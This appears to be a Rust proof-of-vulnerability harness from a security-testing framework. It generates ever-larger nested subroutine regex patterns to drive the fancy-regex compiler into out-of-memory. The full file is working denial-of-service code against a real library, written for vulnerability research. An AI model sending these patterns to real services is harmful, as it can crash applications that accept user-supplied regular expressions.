// PoV: fancy-regex / progsize — doubling subroutine chain `(a)(\g<1>\g<1>)(\g<2>\g<2>)…`; 2^N program, no max_prog_size
// Amplifier: doubling subroutine chain `(a)(\g<1>\g<1>)(\g<2>\g<2>)…`; 2^N program, no max_prog_size
// Expected terminal signal: out-of-memory.
//
//   cargo run --release --bin pov-01-progsize        # escalate

fn generate(n: u64) -> Vec<u8> {
    let n = n as usize;
    let mut s = String::from("(a)");
    for i in 2..=n {
        s.push_str(&format!("(\\g<{}>\\g<{}>)", i - 1, i - 1));
    }
    s.into_bytes()
}

fn consume(data: &[u8]) -> Result<(), String> {
    let pattern = std::str::from_utf8(data).map_err(|e| e.to_string())?;
    match fancy_regex::Regex::new(pattern) {
        Ok(_re) => Ok(()),
        Err(e) => Err(format!("{e:?}")),
    }
}

// --- self-contained escalation runtime (matches the ttt2.0 PoV output protocol) ---
use std::io::Write;
use std::time::Instant;

fn bounded(msg: &str) -> String {
    let lines: Vec<&str> = msg.lines().take(40).collect();
    lines.join("\n")
}

fn escalate<G, C>(generate: G, consume: C)
where
    G: Fn(u64) -> Vec<u8>,
    C: Fn(&[u8]) -> Result<(), String>,
{
    // 60s watchdog: a background thread prints the terminal lines and exits.
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(60));
        println!("timeout reached");
        let _ = std::io::stdout().flush();
        std::process::exit(3);
    });
    let mut level: u64 = 1;
    loop {
        println!("input at level {} started", level);
        let _ = std::io::stdout().flush();
        let t0 = Instant::now();
        let data = generate(level);
        let gen_us = t0.elapsed().as_micros();
        let t1 = Instant::now();
        // A recoverable Err is a benign per-level domain error (a guard): report and continue.
        // A stack overflow / allocation failure aborts the process uncaught (the real finding).
        match consume(&data) {
            Ok(()) => {
                let load_us = t1.elapsed().as_micros();
                println!(
                    "input at level {} is {} bytes, generated in {}ms and consumed in {}ms",
                    level, data.len(), gen_us, load_us
                );
            }
            Err(e) => {
                println!("--- other exception stacktrace started here --- ");
                println!("at input level {} (consumption)", level);
                println!("{}", bounded(&e));
                println!("--- other exception stacktrace ends here --- ");
            }
        }
        let _ = std::io::stdout().flush();
        level = level.saturating_mul(2);
    }
}

fn main() {
    escalate(generate, consume);
}
